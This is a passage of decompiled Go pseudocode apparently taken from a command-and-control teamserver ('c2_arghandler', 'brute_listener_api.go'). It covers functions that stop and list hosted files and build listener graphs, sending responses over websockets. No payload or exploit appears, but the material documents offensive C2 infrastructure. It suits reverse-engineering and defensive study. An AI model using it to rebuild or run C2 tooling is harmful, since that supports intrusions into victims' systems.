        v37 = (*((__int64 (__golang **)(void *))v55.tab + 3))(v55.data);
        v63 = `net/textproto.CanonicalMIMEHeaderKey`("Content-Type", 12);
        v41 = (uint8 *)v63._0;
        `p_[1]string` = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
        (*`p_[1]string`)[0].len = v31;
        if ( dword_B89DB0 != 0 )
        {
          v22 = runtime.gcWriteBarrier1();
          v21 = v35;
          *v22 = v35;
        }
        else
        {
          v21 = v35;
        }
        v40 = (string *)`p_[1]string`;
        (*`p_[1]string`)[0].str = v21;
        v23 = (void **)runtime.mapassign_faststr(&`RTYPE_net/textproto.MIMEHeader`, v37, v41, v63._1);
        v23[1] = &unk_1;
        v23[2] = &unk_1;
        if ( dword_B89DB0 != 0 )
        {
          v25 = runtime.gcWriteBarrier2();
          v24 = v40;
          *v25 = v40;
          v25[1] = *v23;
        }
        else
        {
          v24 = v40;
        }
        *v23 = v24;
        v67 = ((_3__QWORDs (__golang *)(void *, __int64, _QWORD, _QWORD))*((_QWORD *)v55.tab + 4))(
                v55.data,
                v38,
                All._1,
                All._2);
        if ( v67._1 != 0 )
        {
          v65 = ((_2__QWORDs (__golang *)(_QWORD))*(_QWORD *)(v67._1 + 24LL))(v67._2);
          v43 = 0;
          v26 = runtime.convTstring(v65._0, v65._1);
          *(_QWORD *)&v43 = &RTYPE_string;
          *((_QWORD *)&v43 + 1) = v26;
          v64 = fmt.Sprintf("Websocket error: %s", 19, &v43, 1, 1);
          v41 = (uint8 *)v64._0;
          `p_struct { F uintptr; .autotmp_42 string }` = (`struct { F uintptr; .autotmp_42 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_42 string }`);
          `p_struct { F uintptr; .autotmp_42 string }`->.F = (uintptr)`main.(*c2_arghandler).serve_hosted_file.func5`;
          `p_struct { F uintptr; .autotmp_42 string }`->.autotmp_42.len = v64._1;
          if ( dword_B89DB0 != 0 )
          {
            v28 = runtime.gcWriteBarrier1();
            v27 = v41;
            *v28 = v41;
          }
          else
          {
            v27 = v41;
          }
          `p_struct { F uintptr; .autotmp_42 string }`->.autotmp_42.str = v27;
          runtime.newproc(`p_struct { F uintptr; .autotmp_42 string }`);
        }
      }
      (*v46)();
    }
  }
}


/* ---- main.(*c2_arghandler).serve_hosted_file.func1  @ ./brute_listener_api.go:3154  ---- */


/* ---- main.(*c2_arghandler).serve_hosted_file.func2  @ ./brute_listener_api.go:3158  ---- */


/* ---- main.(*c2_arghandler).serve_hosted_file.func3  @ ./brute_listener_api.go:3162  ---- */


/* ---- main.(*c2_arghandler).serve_hosted_file.func4  @ ./brute_listener_api.go:3165  ---- */


/* ---- main.(*c2_arghandler).serve_hosted_file.func5  @ ./brute_listener_api.go:3169  ---- */


/* ---- main.br_stophosting  @ ./brute_listener_api.go:3180  ---- */
// main.br_stophosting
__int64 __golang main.br_stophosting(__int64 a1, __int64 a2, __int64 a3, __int64 a4, __int64 a5)
{
  __int64 v5; // r14
  _QWORD *v6; // rax
  void *v7; // rdx
  _QWORD *v8; // rax
  void *v9; // rcx
  _QWORD *v10; // rax
  __int64 v11; // rdx
  void **v12; // r11
  __int64 *v13; // rdx
  __int64 v14; // r10
  __int64 v15; // rdx
  __int64 v16; // rax
  __int64 v17; // rax
  uint8 *v18; // rcx
  void **v19; // r11
  uint8 **v20; // rax
  void **v21; // rax
  uint8 *v22; // rdx
  void **v23; // r11
  __int64 v24; // rax
  __int64 v25; // rax
  void **v27; // rax
  void *v28; // rcx
  void **v29; // r11
  __int64 v30; // rbx
  _QWORD *v31; // rax
  void *v32; // rdx
  _QWORD *v33; // rax
  void *v34; // rcx
  _QWORD *v35; // rax
  __int64 v36; // rdx
  void **v37; // r11
  _QWORD *v38; // rax
  __int64 v39; // rcx
  void **v40; // r11
  __int64 v41; // rax
  __int64 v42; // rax
  uint8 *v43; // rcx
  void **v44; // r11
  __int64 v45; // rax
  __int64 v46; // rbx
  void *v47; // [rsp+40h] [rbp-F8h]
  __int64 v48; // [rsp+48h] [rbp-F0h]
  __int64 v49; // [rsp+50h] [rbp-E8h]
  uint8 *v50; // [rsp+58h] [rbp-E0h]
  __int64 v51; // [rsp+60h] [rbp-D8h]
  __int64 v52; // [rsp+68h] [rbp-D0h]
  __int64 v53; // [rsp+68h] [rbp-D0h]
  void *v54; // [rsp+70h] [rbp-C8h]
  __int64 v55; // [rsp+78h] [rbp-C0h]
  __int64 v56; // [rsp+80h] [rbp-B8h]
  __int64 v57; // [rsp+88h] [rbp-B0h]
  uint8 *v58; // [rsp+90h] [rbp-A8h] BYREF
  __int64 v59; // [rsp+98h] [rbp-A0h]
  __int64 v60; // [rsp+A0h] [rbp-98h]
  __int64 v61; // [rsp+A8h] [rbp-90h]
  __int128 v62; // [rsp+B0h] [rbp-88h] BYREF
  __int128 v63; // [rsp+C0h] [rbp-78h]
  _QWORD v64[13]; // [rsp+D0h] [rbp-68h] BYREF
  __int64 v65; // [rsp+140h] [rbp+8h]
  __int64 v66; // [rsp+148h] [rbp+10h]
  __int64 v67; // [rsp+148h] [rbp+10h]
  __int64 v68; // [rsp+150h] [rbp+18h]
  __int64 v69; // [rsp+150h] [rbp+18h]
  __int64 v70; // [rsp+158h] [rbp+20h]
  __int64 v71; // [rsp+160h] [rbp+28h]
  `struct { F uintptr; .autotmp_27 string }` *`p_struct { F uintptr; .autotmp_27 string }`; // 0:rax.8
  `struct { F uintptr; .autotmp_28 string }` *`p_struct { F uintptr; .autotmp_28 string }`; // 0:rax.8
  __QWORD__BYTE v74; // 0:kr00_16.16
  _2__QWORDs v75; // 0:kr10_16.16
  _2__QWORDs v76; // 0:kr60_16.16
  _2__QWORDs v77; // 0:kr70_16.16
  _2__QWORDs v78; // 0:kr80_16.16
  _3__QWORDs v79; // 0:kr20_24.24
  _2__DWORDs__QWORD_6__DWORDs v80; // 0:kr38_40.40

  while ( (unsigned __int64)&v58 <= *(_QWORD *)(v5 + 16) )
  {
    v65 = a1;
    v67 = a2;
    v69 = a3;
    v70 = a4;
    v71 = a5;
    runtime.morestack_noctxt(a1);
    a1 = v65;
    a2 = v67;
    a3 = v69;
    a4 = v70;
    a5 = v71;
  }
  v68 = a3;
  v61 = a4;
  v60 = a5;
  v51 = a1;
  v66 = a2;
  v52 = runtime.makemap_small(a1);
  v6 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v52, "access", 6);
  *v6 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v7 = (void *)v6[1];
    *runtime.gcWriteBarrier1() = v7;
  }
  v6[1] = &unk_B2D6C8;
  v8 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v52, "status", 6);
  *v8 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v9 = (void *)v8[1];
    *runtime.gcWriteBarrier1() = v9;
  }
  v8[1] = &unk_B2D6C0;
  v59 = runtime.convT64(v51);
  v10 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v52, "task", 4);
  *v10 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v12 = runtime.gcWriteBarrier2();
    v11 = v59;
    *v12 = (void *)v59;
    v12[1] = (void *)v10[1];
  }
  else
  {
    v11 = v59;
  }
  v10[1] = v11;
  v74 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v60, "hosted", 6);
  if ( v74._1 == 0 )
    return main.write_websocket(v61, v52);
  if ( *(RTYPE **)v74._0 == &RTYPE_string )
  {
    v13 = *(__int64 **)(v74._0 + 8LL);
    v14 = *v13;
    v15 = v13[1];
  }
  else
  {
    v15 = 0;
    v14 = 0;
  }
  if ( *(RTYPE **)v74._0 != &RTYPE_string )
    return main.write_websocket(v61, v52);
  v49 = v15;
  v57 = v14;
  v79 = strings.genSplit(v14, v15, L"/", 1, 0, -1);
  if ( v79._1 <= 1u )
    runtime.panicIndex(1, v79._1, v79._1);
  v56 = *(_QWORD *)(v79._0 + 16LL);
  v48 = *(_QWORD *)(v79._0 + 24LL);
  v75 = runtime.concatstring2(0, "hosted/", 7, v56, v48);
  v80 = os.Remove(v75._0, v75._1);
  LODWORD(v45) = v80._0;
  LODWORD(v46) = v80._1;
  if ( v45 != 0 )
  {
    v78 = ((_2__QWORDs (__golang *)(__int64))*(_QWORD *)(v45 + 24))(v46);
    v58 = (uint8 *)v78._0;
    v62 = 0;
    v63 = 0;
    v16 = runtime.convTstring(v56, v48);
    *(_QWORD *)&v62 = &RTYPE_string;
    *((_QWORD *)&v62 + 1) = v16;
    v17 = runtime.convTstring(v58, v78._1);
    *(_QWORD *)&v63 = &RTYPE_string;
    *((_QWORD *)&v63 + 1) = v17;
    v76 = fmt.Sprintf("Error removing file: %s => %s", 29, &v62, 2, 2);
    v58 = (uint8 *)v76._0;
    `p_struct { F uintptr; .autotmp_27 string }` = (`struct { F uintptr; .autotmp_27 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_27 string }`);
    `p_struct { F uintptr; .autotmp_27 string }`->.F = (uintptr)main.br_stophosting.func1;
    `p_struct { F uintptr; .autotmp_27 string }`->.autotmp_27.len = v76._1;
    if ( dword_B89DB0 != 0 )
    {
      v19 = runtime.gcWriteBarrier1();
      v18 = v58;
      *v19 = v58;
    }
    else
    {
      v18 = v58;
    }
    `p_struct { F uintptr; .autotmp_27 string }`->.autotmp_27.str = v18;
    runtime.newproc(`p_struct { F uintptr; .autotmp_27 string }`);
  }
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  v20 = (uint8 **)runtime.mapaccess1_faststr(&`RTYPE_map[string]string`, qword_B591B0, v57, v49);
  v50 = v20[1];
  v58 = *v20;
  v21 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string]string`, qword_B591B8, v57, v49);
  v21[1] = v50;
  if ( dword_B89DB0 != 0 )
  {
    v23 = runtime.gcWriteBarrier2();
    v22 = v58;
    *v23 = v58;
    v23[1] = *v21;
  }
  else
  {
    v22 = v58;
  }
  *v21 = v22;
  v24 = runtime.mapdelete_faststr(&`RTYPE_map[string]string`, qword_B591B0, v57, v49);
  v55 = runtime.makemap_small(v24);
  memset(v64, 0, 96);
  v25 = runtime.mapiterinit(&`RTYPE_map[string]string`, qword_B591B0, v64);
  while ( v64[0] != 0 )
  {
    v47 = *(void **)(v64[1] + 8LL);
    v54 = *(void **)v64[1];
    v27 = (void **)runtime.mapassign_faststr(
                     &`RTYPE_map[string]string`,
                     v55,
                     *(_QWORD *)v64[0],
                     *(_QWORD *)(v64[0] + 8LL));
    v27[1] = v47;
    if ( dword_B89DB0 != 0 )
    {
      v29 = runtime.gcWriteBarrier2();
      v28 = v54;
      *v29 = v54;
      v29[1] = *v27;
    }
    else
    {
      v28 = v54;
    }
    *v27 = v28;
    v25 = runtime.mapiternext(v64);
  }
  v30 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( (_DWORD)v30 != 0 )
    v25 = `sync.(*Mutex).unlockSlow`(&stru_B898E8, v30);
  v53 = runtime.makemap_small(v25);
  v31 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v53, "access", 6);
  *v31 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v32 = (void *)v31[1];
    *runtime.gcWriteBarrier1() = v32;
  }
  v31[1] = &unk_B2D6C8;
  v33 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v53, "status", 6);
  *v33 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v34 = (void *)v33[1];
    *runtime.gcWriteBarrier1() = v34;
  }
  v33[1] = &unk_B2D6C8;
  v59 = runtime.convT64(v51);
  v35 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v53, "task", 4);
  *v35 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v37 = runtime.gcWriteBarrier2();
    v36 = v59;
    *v37 = (void *)v59;
    v37[1] = (void *)v35[1];
  }
  else
  {
    v36 = v59;
  }
  v35[1] = v36;
  v38 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v53, "hosted", 6);
  *v38 = &`RTYPE_map[string]string`;
  if ( dword_B89DB0 != 0 )
  {
    v40 = runtime.gcWriteBarrier2();
    v39 = v55;
    *v40 = (void *)v55;
    v40[1] = (void *)v38[1];
  }
  else
  {
    v39 = v55;
  }
  v38[1] = v39;
  v62 = 0;
  v63 = 0;
  v41 = runtime.convTstring(v57, v49);
  *(_QWORD *)&v62 = &RTYPE_string;
  *((_QWORD *)&v62 + 1) = v41;
  v42 = runtime.convTstring(v66, v68);
  *(_QWORD *)&v63 = &RTYPE_string;
  *((_QWORD *)&v63 + 1) = v42;
  v77 = fmt.Sprintf("Removed hosted file: %s => %s", 29, &v62, 2, 2);
  v58 = (uint8 *)v77._0;
  `p_struct { F uintptr; .autotmp_28 string }` = (`struct { F uintptr; .autotmp_28 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_28 string }`);
  `p_struct { F uintptr; .autotmp_28 string }`->.F = (uintptr)main.br_stophosting.func2;
  `p_struct { F uintptr; .autotmp_28 string }`->.autotmp_28.len = v77._1;
  if ( dword_B89DB0 != 0 )
  {
    v44 = runtime.gcWriteBarrier1();
    v43 = v58;
    *v44 = v58;
  }
  else
  {
    v43 = v58;
  }
  `p_struct { F uintptr; .autotmp_28 string }`->.autotmp_28.str = v43;
  runtime.newproc(`p_struct { F uintptr; .autotmp_28 string }`);
  return main.write_websocket(v61, v53);
}


/* ---- main.br_stophosting.func1  @ ./brute_listener_api.go:3193  ---- */


/* ---- main.br_stophosting.func2  @ ./brute_listener_api.go:3209  ---- */


/* ---- main.br_listhosted  @ ./brute_listener_api.go:3219  ---- */
// main.br_listhosted
__int64 __golang main.br_listhosted(__int64 a1, __int64 a2)
{
  __int64 v2; // r14
  __int64 v3; // rax
  void **v4; // rax
  void *v5; // rcx
  void **v6; // r11
  __int64 v7; // rbx
  _QWORD *v8; // rax
  void *v9; // rdx
  _QWORD *v10; // rax
  void *v11; // rcx
  _QWORD *v12; // rax
  __int64 v13; // rdx
  void **v14; // r11
  _QWORD *v15; // rax
  __int64 v16; // rcx
  void **v17; // r11
  void *v19; // [rsp+30h] [rbp-A0h]
  __int64 v20; // [rsp+38h] [rbp-98h]
  __int64 v21; // [rsp+40h] [rbp-90h]
  void *v22; // [rsp+48h] [rbp-88h]
  __int64 v23; // [rsp+50h] [rbp-80h]
  __int64 v24; // [rsp+58h] [rbp-78h]
  __int64 v25; // [rsp+60h] [rbp-70h]
  _QWORD v26[13]; // [rsp+68h] [rbp-68h] BYREF
  __int64 v27; // [rsp+D8h] [rbp+8h]
  __int64 v28; // [rsp+E0h] [rbp+10h]

  while ( (unsigned __int64)&v26[5] <= *(_QWORD *)(v2 + 16) )
  {
    v27 = a1;
    v28 = a2;
    runtime.morestack_noctxt(a1);
    a1 = v27;
    a2 = v28;
  }
  v25 = a2;
  v20 = a1;
  v23 = runtime.makemap_small(a1);
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  memset(v26, 0, 96);
  v3 = runtime.mapiterinit(&`RTYPE_map[string]string`, qword_B591B0, v26);
  while ( v26[0] != 0 )
  {
    v19 = *(void **)(v26[1] + 8LL);
    v22 = *(void **)v26[1];
    v4 = (void **)runtime.mapassign_faststr(
                    &`RTYPE_map[string]string`,
                    v23,
                    *(_QWORD *)v26[0],
                    *(_QWORD *)(v26[0] + 8LL));
    v4[1] = v19;
    if ( dword_B89DB0 != 0 )
    {
      v6 = runtime.gcWriteBarrier2();
      v5 = v22;
      *v6 = v22;
      v6[1] = *v4;
    }
    else
    {
      v5 = v22;
    }
    *v4 = v5;
    v3 = runtime.mapiternext(v26);
  }
  v7 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( (_DWORD)v7 != 0 )
    v3 = `sync.(*Mutex).unlockSlow`(&stru_B898E8, v7);
  v21 = runtime.makemap_small(v3);
  v8 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v21, "access", 6);
  *v8 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v9 = (void *)v8[1];
    *runtime.gcWriteBarrier1() = v9;
  }
  v8[1] = &unk_B2D6C8;
  v10 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v21, "status", 6);
  *v10 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v11 = (void *)v10[1];
    *runtime.gcWriteBarrier1() = v11;
  }
  v10[1] = &unk_B2D6C8;
  v24 = runtime.convT64(v20);
  v12 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v21, "task", 4);
  *v12 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v14 = runtime.gcWriteBarrier2();
    v13 = v24;
    *v14 = (void *)v24;
    v14[1] = (void *)v12[1];
  }
  else
  {
    v13 = v24;
  }
  v12[1] = v13;
  v15 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v21, "hosted", 6);
  *v15 = &`RTYPE_map[string]string`;
  if ( dword_B89DB0 != 0 )
  {
    v17 = runtime.gcWriteBarrier2();
    v16 = v23;
    *v17 = (void *)v23;
    v17[1] = (void *)v15[1];
  }
  else
  {
    v16 = v23;
  }
  v15[1] = v16;
  return main.write_websocket(v25, v21);
}


/* ---- main.br_listenergraph  @ ./brute_listener_api.go:3235  ---- */
// main.br_listenergraph
__int64 __golang main.br_listenergraph(__int64 a1, __int64 a2, __int64 a3)
{
  __int64 v3; // r14
  _QWORD *v4; // rax
  void *v5; // rdx
  _QWORD *v6; // rax
  void *v7; // rcx
  _QWORD *v8; // rax
  __int64 v9; // rdx
  void **v10; // r11
  __int64 *v11; // rdx
  __int64 v12; // r8
  __int64 v13; // rdx
  unsigned __int32 v14; // edx
  __int64 v15; // rdx
  __int64 v16; // rsi
  __int64 v17; // r8
  __int64 v18; // rbx
  __int64 v19; // r9
  __int64 v20; // r8
  __int64 v21; // rsi
  _QWORD *v22; // rax
  __int64 v23; // rdx
  void **v24; // r11
  _QWORD *v25; // rax
  __int64 v26; // rcx
  void **v27; // r11
  __int64 v28; // rax
  _QWORD *v29; // rax
  void *v30; // rdx
  _QWORD *v31; // rax
  void *v32; // rcx
  _QWORD *v33; // rax
  __int64 v34; // rcx
  void **v35; // r11
  __int64 v36; // rax
  _QWORD *v38; // rax
  void *v39; // rcx
  void **v40; // r11
  _QWORD *v41; // rax
  void *v42; // rdx
  _QWORD *v43; // rax
  void *v44; // rcx
  _QWORD *v45; // rax
  __int64 v46; // rdx
  void **v47; // r11
  _QWORD *v48; // rax
  __int64 v49; // rsi
  void **v50; // r11
  _QWORD *v51; // rax
  __int64 v52; // rsi
  void **v53; // r11
  _QWORD *v54; // rax
  void *v55; // rcx
  void **v56; // r11
  __int64 v57; // rbx
  __int64 v58; // rax
  char v59; // bl
  __int64 v60; // rax
  __int64 v61; // [rsp+38h] [rbp-E8h]
  __int64 v62; // [rsp+40h] [rbp-E0h]
  __int64 v63; // [rsp+48h] [rbp-D8h]
  __int64 v64; // [rsp+50h] [rbp-D0h]
  __int64 v65; // [rsp+58h] [rbp-C8h]
  __int64 v66; // [rsp+60h] [rbp-C0h]
  __int64 v67; // [rsp+68h] [rbp-B8h]
  __int64 v68; // [rsp+68h] [rbp-B8h]
  __int64 v69; // [rsp+68h] [rbp-B8h]
  void *v70; // [rsp+70h] [rbp-B0h]
  void *v71; // [rsp+78h] [rbp-A8h]
  __int64 v72; // [rsp+80h] [rbp-A0h]
  __int64 v73; // [rsp+88h] [rbp-98h]
  __int64 v74; // [rsp+90h] [rbp-90h] BYREF
  __int64 v75; // [rsp+98h] [rbp-88h]
  __int64 v76; // [rsp+A0h] [rbp-80h]
  __int64 v77; // [rsp+A8h] [rbp-78h]
  __int64 v78; // [rsp+B0h] [rbp-70h]
  _QWORD v79[13]; // [rsp+B8h] [rbp-68h] BYREF
  __int64 v80; // [rsp+128h] [rbp+8h]
  __int64 v81; // [rsp+130h] [rbp+10h]
  __int64 v82; // [rsp+138h] [rbp+18h]
  __QWORD__BYTE v83; // 0:kr00_16.16
  __QWORD__BYTE v84; // 0:kr10_16.16
  __QWORD__BYTE v85; // 0:kr20_16.16
  __QWORD__BYTE v86; // 0:kr30_16.16

  while ( (unsigned __int64)&v74 <= *(_QWORD *)(v3 + 16) )
  {
    v80 = a1;
    v81 = a2;
    v82 = a3;
    runtime.morestack_noctxt(a1);
    a1 = v80;
    a2 = v81;
    a3 = v82;
  }
  v78 = a2;
  v77 = a3;
  v66 = a1;
  v67 = runtime.makemap_small(a1);
  v4 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v67, "access", 6);
  *v4 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v5 = (void *)v4[1];
    *runtime.gcWriteBarrier1() = v5;
  }
  v4[1] = &unk_B2D6C8;
  v6 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v67, "status", 6);
  *v6 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v7 = (void *)v6[1];
    *runtime.gcWriteBarrier1() = v7;
  }
  v6[1] = &unk_B2D6C0;
  v76 = runtime.convT64(v66);
  v8 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v67, "task", 4);
  *v8 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v10 = runtime.gcWriteBarrier2();
    v9 = v76;
    *v10 = (void *)v76;
    v10[1] = (void *)v8[1];
  }
  else
  {
    v9 = v76;
  }
  v8[1] = v9;
  v83 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v77, "listener", 8);
  if ( v83._1 != 0 )
  {
    if ( *(RTYPE **)v83._0 == &RTYPE_string )
    {
      v11 = *(__int64 **)(v83._0 + 8LL);
      v12 = *v11;
      v13 = v11[1];
    }
    else
    {
      v13 = 0;
      v12 = 0;
    }
    if ( *(RTYPE **)v83._0 == &RTYPE_string )
    {
      v65 = v13;
      v74 = v12;
      v84 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v77, "path", 4);
      if ( v84._1 != 0 )
      {
        v71 = *(void **)(v84._0 + 8LL);
        v62 = *(_QWORD *)v84._0;
        if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
          `sync.(*Mutex).lockSlow`(&stru_B898E8);
        v85 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B59100, v74, v65);
        v58 = v85._0;
        v59 = v85._1;
        v14 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
        if ( v14 != 0 )
        {
          v58 = `sync.(*Mutex).unlockSlow`(&stru_B898E8, v14);
          v59 = v85._1;
        }
        if ( v59 != 0 )
        {
          if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
            `sync.(*Mutex).lockSlow`(&stru_B898E8);
          v86 = runtime.mapaccess2_faststr(&`RTYPE_map[string][]map[string]interface {}`, qword_B59180, v74, v65);
          v60 = v86._0;
          v15 = *(_QWORD *)v86._0;
          v16 = *(_QWORD *)(v86._0 + 8LL);
          v17 = *(_QWORD *)(v86._0 + 16LL);
          v18 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
          v19 = 0;
          if ( v86._1 != 0 )
            v19 = v17;
          v64 = v19;
          v20 = 0;
          if ( v86._1 != 0 )
            v20 = v16;
          v63 = v20;
          v21 = 0;
          if ( v86._1 != 0 )
            v21 = v15;
          v73 = v21;
          if ( (_DWORD)v18 != 0 )
            v60 = `sync.(*Mutex).unlockSlow`(&stru_B898E8, v18);
          v75 = runtime.makemap_small(v60);
          v76 = runtime.convTstring(v74, v65);
          v22 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v75, "name", 4);
          *v22 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v24 = runtime.gcWriteBarrier2();
            v23 = v76;
            *v24 = (void *)v76;
            v24[1] = (void *)v22[1];
          }
          else
          {
            v23 = v76;
          }
          v22[1] = v23;
          if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
            `sync.(*Mutex).lockSlow`(&stru_B898E8);
          v76 = runtime.convTslice(v73, v63, v64);
          v25 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v75, "children", 8);
          *v25 = &`RTYPE_[]map[string]interface {}`;
          if ( dword_B89DB0 != 0 )
          {
            v27 = runtime.gcWriteBarrier2();
            v26 = v76;
            *v27 = (void *)v76;
            v27[1] = (void *)v25[1];
          }
          else
          {
            v26 = v76;
          }
          v25[1] = v26;
          v72 = runtime.makemap_small(v25);
          memset(v79, 0, 96);
          v28 = runtime.mapiterinit(&`RTYPE_map[string]interface {}`, qword_B590B0, v79);
          while ( v79[0] != 0 )
          {
            v61 = *(_QWORD *)v79[1];
            v70 = *(void **)(v79[1] + 8LL);
            v38 = (_QWORD *)runtime.mapassign_faststr(
                              &`RTYPE_map[string]interface {}`,
                              v72,
                              *(_QWORD *)v79[0],
                              *(_QWORD *)(v79[0] + 8LL));
            *v38 = v61;
            if ( dword_B89DB0 != 0 )
            {
              v40 = runtime.gcWriteBarrier2();
              v39 = v70;
              *v40 = v70;
              v40[1] = (void *)v38[1];
            }
            else
            {
              v39 = v70;
            }
            v38[1] = v39;
            v28 = runtime.mapiternext(v79);
          }
          v69 = runtime.makemap_small(v28);
          v41 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v69, "access", 6);
          *v41 = &RTYPE_bool;
          if ( dword_B89DB0 != 0 )
          {
            v42 = (void *)v41[1];
            *runtime.gcWriteBarrier1() = v42;
          }
          v41[1] = &unk_B2D6C8;
          v43 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v69, "status", 6);
          *v43 = &RTYPE_bool;
          if ( dword_B89DB0 != 0 )
          {
            v44 = (void *)v43[1];
            *runtime.gcWriteBarrier1() = v44;
          }
          v43[1] = &unk_B2D6C8;
          v76 = runtime.convT64(v66);
          v45 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v69, "task", 4);
          *v45 = &RTYPE_int;
          if ( dword_B89DB0 != 0 )
          {
            v47 = runtime.gcWriteBarrier2();
            v46 = v76;
            *v47 = (void *)v76;
            v47[1] = (void *)v45[1];
          }
          else
          {
            v46 = v76;
          }
          v45[1] = v46;
          v48 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v69, "graphs", 6);
          *v48 = &`RTYPE_map[string]interface {}`;
          if ( dword_B89DB0 != 0 )
          {
            v50 = runtime.gcWriteBarrier2();
            v49 = v75;
            *v50 = (void *)v75;
            v50[1] = (void *)v48[1];
          }
          else
          {
            v49 = v75;
          }
          v48[1] = v49;
          v51 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v69, "graph_meta", 10);
          *v51 = &`RTYPE_map[string]interface {}`;
          if ( dword_B89DB0 != 0 )
          {
            v53 = runtime.gcWriteBarrier2();
            v52 = v72;
            *v53 = (void *)v72;
            v53[1] = (void *)v51[1];
          }
          else
          {
            v52 = v72;
          }
          v51[1] = v52;
          v54 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v69, "path", 4);
          *v54 = v62;
          if ( dword_B89DB0 != 0 )
          {
            v56 = runtime.gcWriteBarrier2();
            v55 = v71;
            *v56 = v71;
            v56[1] = (void *)v54[1];
          }
          else
          {
            v55 = v71;
          }
          v54[1] = v55;
          v57 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
          if ( (_DWORD)v57 != 0 )
            `sync.(*Mutex).unlockSlow`(&stru_B898E8, v57);
          v36 = v69;
        }
        else
        {
          v68 = runtime.makemap_small(v58);
          v29 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v68, "access", 6);
          *v29 = &RTYPE_bool;
          if ( dword_B89DB0 != 0 )
          {
            v30 = (void *)v29[1];
            *runtime.gcWriteBarrier1() = v30;
          }
          v29[1] = &unk_B2D6C8;
          v31 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v68, "status", 6);
          *v31 = &RTYPE_bool;
          if ( dword_B89DB0 != 0 )
          {
            v32 = (void *)v31[1];
            *runtime.gcWriteBarrier1() = v32;
          }
          v31[1] = &unk_B2D6C0;
          v76 = runtime.convT64(v66);
          v33 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v68, "task", 4);
          *v33 = &RTYPE_int;
          if ( dword_B89DB0 != 0 )
          {
            v35 = runtime.gcWriteBarrier2();
            v34 = v76;
            *v35 = (void *)v76;
            v35[1] = (void *)v33[1];
          }
          else
          {
            v34 = v76;
          }
          v33[1] = v34;
          v36 = v68;
        }
      }
      else
      {
        v36 = v67;
      }
    }
    else
    {
      v36 = v67;
    }
  }
  else
  {
    v36 = v67;
  }
  return main.write_websocket(v78, v36);
}


/* ---- main.br_manage_creds  @ ./brute_listener_api.go:3290  ---- */
// main.br_manage_creds
__int64 __golang main.br_manage_creds(__int64 a1, __int64 a2, __int64 a3)
{
  __int64 v3; // r14
